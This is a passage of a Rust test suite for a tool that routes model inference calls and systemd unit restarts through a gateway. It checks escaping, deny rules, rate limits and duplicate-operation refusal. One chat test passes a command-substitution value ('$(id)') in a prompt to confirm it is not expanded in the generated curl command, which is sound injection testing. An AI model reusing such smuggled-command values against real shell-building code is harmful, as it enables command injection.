    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "rerank", "node": "workstation", "model": "rr", "input": ["d0"], "operation_id": op("rr")}));
    assert_eq!(class(&v), "invalid_arguments", "rerank needs a query");
}

#[test]
fn chat_falls_back_to_the_gateway_only_when_direct_never_connected() {
    let gw = Gw::new(|cmd| {
        Ok(if cmd.ends_with("/v1/models") {
            out("{\"data\":[{\"id\":\"tiny\",\"kind\":\"llama\"}]}", 0)
        } else {
            out("{\"model\":\"tiny\",\"choices\":[{\"message\":{\"content\":\"hi\"},\"finish_reason\":\"stop\"}],\"usage\":{\"prompt_tokens\":3,\"completion_tokens\":1}}", 0)
        })
    });
    let mut c = cfg(closed_port());
    c.infer_timeout_ms = 60_000; // default: the gateway POST is capped at 55 s
    let id = op("gwchat");
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "tiny", "prompt": "it's $(id)", "max_tokens": 64, "operation_id": id}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["src"], json!("gateway:gpu_node"));
    assert!(v["data"]["provenance"].as_str().unwrap().contains("via=gateway"));
    let calls = gw.calls();
    assert_eq!(calls.len(), 2);
    assert!(calls[0].2.starts_with("ro-model-models-"));
    assert_eq!(calls[1].2, id, "the POST carries the caller's operation_id");
    assert!(!calls[1].1.contains("$(id)") && calls[1].1.contains("curl -fsS -m55 "), "{}", calls[1].1);
    let body: Value = serde_json::from_str(&payload(&calls[1].1)).unwrap();
    assert_eq!(body["messages"][0]["content"], json!("it's $(id)"));
    assert_eq!(body["max_tokens"], json!(64));
    // Too large for one gateway command: refused, not truncated.
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "tiny", "prompt": "y".repeat(20_000), "operation_id": op("gwchat")}));
    assert_eq!(class(&v), "too_large", "{}", v);
}

#[test]
fn chat_timeout_is_outcome_unknown_and_never_retried_via_gateway() {
    // Accepts the connection, answers /v1/models, then never answers the POST.
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    std::thread::spawn(move || {
        let mut keep = Vec::new();
        for mut s in l.incoming().flatten() {
            let mut b = [0u8; 4096];
            let n = s.read(&mut b).unwrap_or(0);
            if String::from_utf8_lossy(&b[..n]).starts_with("GET /v1/models") {
                let body = "{\"data\":[{\"id\":\"slow\",\"kind\":\"llama\"}]}";
                let _ = s.write_all(format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{}", body.len(), body).as_bytes());
            } else {
                keep.push(s);
            }
        }
    });
    let mut c = cfg(port);
    c.infer_timeout_ms = 1_000;
    let gw = Gw::ok("");
    let id = op("slow");
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "slow", "prompt": "p", "operation_id": id}));
    assert_eq!(class(&v), "timeout", "{}", v);
    assert_eq!(v["error"]["outcome"], json!("unknown"));
    assert_eq!(v["error"]["operation_id"], json!(id));
    assert!(gw.calls().is_empty(), "a sent request is never replayed through the gateway");
}

// ------------------------------------------------------------------ review fixes (0.3.0 write review)

/// Run a rendered template under bash with shell functions standing in for
/// curl/systemctl (functions win over PATH, so nothing real is ever called).
fn run_fake_shell(home: &std::path::Path, fakes: &str, cmd: &str) -> (i32, String) {
    let script = format!("{}\n{}", fakes, cmd);
    let o = std::process::Command::new("bash").arg("-c").arg(&script).env("HOME", home).output().unwrap();
    (o.status.code().unwrap_or(-1), String::from_utf8_lossy(&o.stdout).to_string())
}

#[test]
fn template_instances_and_every_tunnel_are_never_restarted() {
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg(closed_port());
    for unit in [
        "n4-hold@systemd-exit.service",
        "n4-hold@new4-realmdoor.service",
        "n4-hold@x",
        "n4-rpc@gpu_node.service",
        "new4-gemini-tunnel",
        "new4-gemini-cloudflared.service",
        "new4-workstation-room-vnc-tunnel",
        "n4ware",
        "n4ware.service",
        "n4-netconsole-rx.service",
        "n4-membus-client",
        "n4-power",
    ] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("inst"), "args": {"unit": unit}}));
        assert_eq!(class(&v), "denied", "{} -> {}", unit, v);
    }
    assert!(gw.calls().is_empty(), "nothing may reach the gateway");
    // Ordinary units still go through.
    let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("inst"), "args": {"unit": "n4-worker"}}));
    assert_eq!(v["ok"], json!(true), "{}", v);
}

#[test]
fn restart_template_refuses_unsafe_dependencies_on_the_node() {
    // Gateway answer for the template's dependency gate: exit 4 -> denied, restarted:false.
    let gw = Gw::new(|_| Ok(out("unsafe_dependency:systemd-exit.service\n", 4)));
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "workstation", "operation_id": op("dep"), "args": {"unit": "n4-worker"}}));
    assert_eq!(class(&v), "denied", "{}", v);
    assert_eq!(v["error"]["restarted"], json!(false));
    assert!(v["error"].get("outcome").is_none());

    // The real rendered template under bash with a fake systemctl.
    let home = tmp_dir();
    let cmd = super::templates::Tpl::UnitRestart { unit: "n4-worker".into() }.render();
    let fake = |fwd: &str, rev: &str| {
        format!(
            "systemctl() {{ case \"$*\" in *'-p LoadState'*) echo loaded;; *'-p Requires,Requisite,BindsTo,Upholds'*) echo '{}';; *'-p ConsistsOf,BoundBy'*) echo '{}';; *restart*) touch \"$HOME/restarted\";; *) echo ActiveState=active;; esac; }}; sleep() {{ :; }}",
            fwd, rev
        )
    };
    for (fwd, rev, want) in [
        ("systemd-exit.service", "", Some("unsafe_dependency:systemd-exit.service")),
        ("dbus.socket exit.target", "", Some("unsafe_dependency:exit.target")),
        ("pipewire.service", "", Some("unsafe_dependency:pipewire.service")),
        ("new4-realmdoor.service", "", Some("unsafe_dependency:new4-realmdoor.service")),
        ("n4-modeld.service basic.target", "new4-fabric-tunnel.service", Some("unsafe_dependency:new4-fabric-tunnel.service")),
        ("n4-modeld.service basic.target\ndefault.target", "n4-worker-helper.service", None),
        ("", "", None),
    ] {
        let _ = std::fs::remove_file(home.join("restarted"));
        let (code, stdout) = run_fake_shell(&home, &fake(fwd, rev), &cmd);
        match want {
            Some(w) => {
                assert_eq!(code, 4, "{} / {}: {}", fwd, rev, stdout);
                assert!(stdout.starts_with(w), "{}", stdout);
                assert!(!home.join("restarted").exists(), "must not restart with {}", fwd);
            }
            None => {
                assert_eq!(code, 0, "{} / {}: {}", fwd, rev, stdout);
                assert!(home.join("restarted").exists());
            }
        }
    }
}

/// Config whose node host never resolves: a connect error that is NOT a refusal.
fn cfg_unresolvable(port: u16) -> ServicesConfig {
    ServicesConfig::from_value(
        &json!({"hosts": {"workstation": "no-such-host.invalid", "gpu_node": "no-such-host.invalid", "mini_node": "no-such-host.invalid", "server_node": "127.0.0.1"},
                "timeout_ms": 1000,
                "modeld": {"port": port, "nodes": ["workstation", "gpu_node"]},
                "down_cache_ms": 0}),
        "",
    )
    .unwrap()
}

#[test]
fn idle_check_allows_only_connection_refused() {
    let gw = Gw::ok("ActiveState=active\n");
    let c = cfg_unresolvable(closed_port());
    for (node, unit) in [("gpu_node", "n4-modeld"), ("mini_node", "n4-econd")] {
        let v = call_with(&gw, &c, None, "new4_act", json!({"what": "unit.restart", "node": node, "operation_id": op("idle"), "args": {"unit": unit}}));
        assert_eq!(class(&v), "precondition_failed", "{} {} -> {}", node, unit, v);
        assert_eq!(v["error"]["sent"], json!(false));
    }
    assert!(gw.calls().is_empty(), "no restart without idle evidence");
    // A refused port on a reachable host is still proof that nothing listens.
    let v = call_with(&gw, &cfg(closed_port()), None, "new4_act", json!({"what": "unit.restart", "node": "mini_node", "operation_id": op("idle"), "args": {"unit": "n4-econd"}}));
    assert_eq!(v["data"]["idle_check"], json!({"econd": "not_listening"}), "{}", v);
    // The flag itself.
    assert!(super::http::refused(&json!({"class": "unreachable", "refused": true})));
    assert!(!super::http::refused(&json!({"class": "unreachable", "detail": "connect_failed: No route to host"})));
    assert!(!super::http::refused(&json!({"class": "unreachable", "refused": true, "from_cache": true})));
}

#[test]
fn compute_refuses_ids_that_modeld_would_reroute_to_its_default() {
    let (port, seen, _) = fake_http(vec![
        ("/v1/models", 200, json!({"data": [
            {"id": "small-chat", "kind": "llama"}, {"id": "cloud", "kind": "remote"},
            {"id": "whisper", "kind": "whisper"}, {"id": "auto", "kind": "route"}, {"id": "nokind"}]})),
        ("/v1/chat/completions", 200, json!({"model": "small-chat", "choices": [{"message": {"content": "ok"}, "finish_reason": "stop"}], "usage": {}})),
        ("/v1/embeddings", 200, json!({"model": "x", "data": [{"embedding": [1.0]}]})),
    ]);
    let gw = Gw::ok("");
    let c = cfg(port);
    for (action, model) in [("chat", "whisper"), ("chat", "nokind"), ("embed", "auto"), ("embed", "whisper")] {
        let mut a = json!({"action": action, "node": "gpu_node", "model": model, "operation_id": op("kind")});
        if action == "chat" {
            a["prompt"] = json!("p");
        } else {
            a["input"] = json!(["x"]);
        }
        let v = call_with(&gw, &c, None, "new4_model", a);
        assert_eq!(class(&v), "unknown_model", "{} {} -> {}", action, model, v);
        assert!(!v["error"]["models"].as_array().unwrap().contains(&json!(model)));
    }
    assert!(!seen.lock().unwrap().iter().any(|l| l.starts_with("POST")), "nothing posted");
    for model in ["small-chat", "cloud", "auto"] {
        let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": model, "prompt": "p", "operation_id": op("kind")}));
        assert_eq!(v["ok"], json!(true), "{} -> {}", model, v);
    }
    // The gateway path filters the same way.
    let gw2 = Gw::new(|cmd| Ok(if cmd.ends_with("/v1/models") { out("{\"data\":[{\"id\":\"whisper\",\"kind\":\"whisper\"}]}", 0) } else { out("{}", 0) }));
    let v = call_with(&gw2, &cfg(closed_port()), None, "new4_model", json!({"action": "chat", "node": "workstation", "model": "whisper", "prompt": "p", "operation_id": op("kind")}));
    assert_eq!(class(&v), "unknown_model", "{}", v);
    assert_eq!(gw2.calls().len(), 1, "only the ro- models read");
}

#[test]
fn compute_operation_id_is_refused_across_core_processes() {
    let (port, seen) = modeld(json!({"model": "small-chat", "choices": [{"message": {"content": "pong"}, "finish_reason": "stop"}], "usage": {}}));
    let gw = Gw::ok("");
    let c = cfg(port);
    let dir = tmp_dir();
    // Another core process (or this one before a restart) already claimed the id.
    let id = op("dup");
    assert!(act::claim_op(Some(&dir), &id).is_ok());
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "prompt": "p", "operation_id": id}));
    assert_eq!(class(&v), "duplicate_operation_id", "{}", v);
    assert_eq!(v["error"]["sent"], json!(false));
    assert!(!seen.lock().unwrap().iter().any(|l| l.starts_with("POST")));
    // A fresh id is claimed on disk, so the next process refuses it too.
    let id2 = op("dup");
    let v = call_with(&gw, &c, Some(dir.clone()), "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "prompt": "p", "operation_id": id2}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert!(dir.join(act::OPS_DIR).join(&id2).exists());
    assert_eq!(class(&act::claim_op(Some(&dir), &id2).map(|_| json!({})).unwrap_or_else(|e| json!({"error": e}))), "duplicate_operation_id");
}

#[test]
fn embed_full_never_returns_truncated_vectors() {
    let vec1024: Vec<f64> = (0..1024).map(|i| -0.0123456789012345 - (i as f64) * 1.0e-9).collect();
    let rows: Vec<Value> = (0..4).map(|i| json!({"index": i, "embedding": vec1024})).collect();
    let (port, _seen, _) = fake_http(vec![
        ("/v1/models", 200, json!({"data": [{"id": "embed", "kind": "llama"}]})),
        ("/v1/embeddings", 200, json!({"model": "embed", "data": rows, "usage": {"prompt_tokens": 4}})),
    ]);
    let gw = Gw::ok("");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "embed", "node": "workstation", "model": "embed", "input": ["a", "b", "c", "d"], "detail": "full", "operation_id": op("full")}));
    assert_eq!(class(&v), "too_large", "{}", v);
    let max = v["error"]["max_inputs"].as_u64().unwrap();
    assert!((1..4).contains(&max), "{}", v);
    assert_eq!(v["error"]["dims"], json!(1024));
    // Compact still works on the same body.
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "embed", "node": "workstation", "model": "embed", "input": ["a", "b", "c", "d"], "operation_id": op("full")}));
    assert_eq!(v["data"]["dims"], json!(1024), "{}", v);
    // A body under the cap comes back whole.
    let small = json!({"model": "embed", "data": [{"embedding": [1.0, 2.0]}]});
    assert!(super::infer::check_full_fits(super::templates::InferPath::Embed, &small, "workstation", "op-x-12345").is_ok());
}

#[test]
fn rate_file_is_locked_across_processes_and_stale_locks_break() {
    let dir = tmp_dir();
    let lock = dir.join(format!("{}.lock", act::RATE_FILE));
    // Another process holds the lock: we wait for it, then reserve.
    std::fs::write(&lock, "").unwrap();
    let l2 = lock.clone();
    let t = std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_millis(150));
        std::fs::remove_file(l2).unwrap();
    });
    let started = std::time::Instant::now();
    assert!(rate_reserve(Some(&dir), "topic-a", 1_000_000).is_ok());
    assert!(started.elapsed() >= std::time::Duration::from_millis(100), "must have waited for the holder");
    t.join().unwrap();
    assert!(!lock.exists(), "lock released");
    let saved: Value = serde_json::from_str(&std::fs::read_to_string(dir.join(act::RATE_FILE)).unwrap()).unwrap();
    assert_eq!(saved["topic-a"], json!(1_000_000));
    // A crashed holder's old lock is broken.
    let f = std::fs::File::create(&lock).unwrap();
    f.set_modified(std::time::SystemTime::now() - std::time::Duration::from_secs(60)).unwrap();
    drop(f);
    let other = tmp_dir();
    std::fs::rename(&lock, other.join(format!("{}.lock", act::RATE_FILE))).unwrap();
    assert!(rate_reserve(Some(&other), "topic-b", 5).is_ok());
    // Many threads with distinct in-memory keys but one file: exactly one wins.
    let shared = tmp_dir();
    let wins = Arc::new(AtomicU64::new(0));
    let hs: Vec<_> = (0..8)
        .map(|i| {
            let (d, w) = (shared.clone(), wins.clone());
            std::thread::spawn(move || {
                // Fresh mem key per "process": a sub-path alias of the same directory.
                let alias = d.join(format!("x{}", i)).join("..");
                if rate_reserve(Some(&alias), "n4-alerts", 2_000_000 + i).is_ok() {
                    w.fetch_add(1, Ordering::SeqCst);
                }
            })
        })
        .collect();
    for h in hs {
        h.join().unwrap();
    }
    assert_eq!(wins.load(Ordering::SeqCst), 1, "one publish per minute across processes");
}

#[test]
fn publish_template_enforces_one_per_minute_on_the_publishing_node() {
    let home = tmp_dir();
    let cmd = super::templates::Tpl::NtfyPublish { topic: super::templates::PubTopic::Alerts, title: "t".into(), priority: 3, body_b64: "aGk=".into() }.render();
    let fake = "curl() { cat >> \"$HOME/sent\"; echo '{\"id\":\"x\"}'; }";
    let (code, stdout) = run_fake_shell(&home, fake, &cmd);
    assert_eq!(code, 0, "{}", stdout);
    assert_eq!(std::fs::read_to_string(home.join("sent")).unwrap(), "hi");
    // A second core (other host, own act-rate.json) publishing within the minute.
    let (code, stdout) = run_fake_shell(&home, fake, &cmd);
    assert_eq!(code, 75, "{}", stdout);
    assert!(stdout.starts_with("rate_limited:"), "{}", stdout);
    assert_eq!(std::fs::read_to_string(home.join("sent")).unwrap(), "hi", "nothing more published");
    // The other topic has its own budget.
    let cmd2 = super::templates::Tpl::NtfyPublish { topic: super::templates::PubTopic::SentinelIn, title: "t".into(), priority: 3, body_b64: "aGk=".into() }.render();
    assert_eq!(run_fake_shell(&home, fake, &cmd2).0, 0);
    // Core maps exit 75 to rate_limited with retry_after_ms.
    let gw = Gw::new(|_| Ok(out("rate_limited:42\n", 75)));
    let v = call_with(&gw, &cfg(closed_port()), Some(tmp_dir()), "new4_act", json!({"what": "notify.publish", "operation_id": op("gate"), "args": {"message": "x"}}));
    assert_eq!(class(&v), "rate_limited", "{}", v);
    assert_eq!(v["error"]["retry_after_ms"], json!(42_000));
    assert_eq!(v["error"]["published"], json!(false));
}

// ------------------------------------------------------------------ 0.3.1 (live-030 findings)

#[test]
fn chat_answers_with_the_requested_id_and_marks_a_cold_load() {
    let gguf = json!({"model": "/home/user/.local/share/new4/models-cache/Qwen3.5-4B-Q4_K_M.gguf", "choices": [{"message": {"content": "OK"}, "finish_reason": "stop"}], "usage": {"prompt_tokens": 14, "completion_tokens": 2}});
    let (port, _seen, _) = fake_http(vec![
        ("/v1/models", 200, json!({"data": [{"id": "small-chat", "kind": "llama"}]})),
        ("/status", 200, json!({"models": {"small-chat": {"state": "cached", "inflight": 0}}})),
        ("/v1/chat/completions", 200, gguf.clone()),
    ]);
    let gw = Gw::ok("");
    let c = cfg(port);
    let v = call_with(&gw, &c, None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "prompt": "say ok", "operation_id": op("chat")}));
    assert_eq!(v["ok"], json!(true), "{}", v);
    assert_eq!(v["data"]["model"], json!("small-chat"));
    assert_eq!(v["data"]["cold_start"], json!(true));
    assert!(!v.to_string().contains("/home/"), "{}", v);
    // Already running: no cold_start flag.
    let (port, _seen, _) = fake_http(vec![
        ("/v1/models", 200, json!({"data": [{"id": "small-chat", "kind": "llama"}]})),
        ("/status", 200, json!({"models": {"small-chat": {"state": "running", "inflight": 0}}})),
        ("/v1/chat/completions", 200, gguf),
    ]);
    let v = call_with(&gw, &cfg(port), None, "new4_model", json!({"action": "chat", "node": "gpu_node", "model": "small-chat", "prompt": "say ok", "operation_id": op("chat")}));
    assert_eq!(v["data"]["model"], json!("small-chat"));
    assert!(v["data"].get("cold_start").is_none(), "{}", v);
}

// ------------------------------------------------------------------ 0.3.1 review fixes

#[test]
fn cold_probe_never_marks_modeld_down() {
    // Review 0.3.1: the 1500 ms /status probe used the endpoint's down-cache,
    // so a connect slower than 1.5 s (or a refused probe) marked modeld down
    // for live_ids and new4_model list. A failed probe must leave no trace.
    let port = closed_port();
    let e = super::config::HttpEndpoint { host: "127.0.0.1".into(), port, timeout_ms: 5000 };
    assert_eq!(super::infer::cold_state(&e, "small-chat"), None);
    assert!(!super::http::down_cached(&e.key()), "probe failure went into the down-cache");
    // A real call with a down-cache still probes the endpoint itself.
    let x = super::http::fetch_json(&e, "/v1/models", None, 60_000).unwrap_err();
    assert!(x.get("from_cache").is_none(), "{}", x);
}
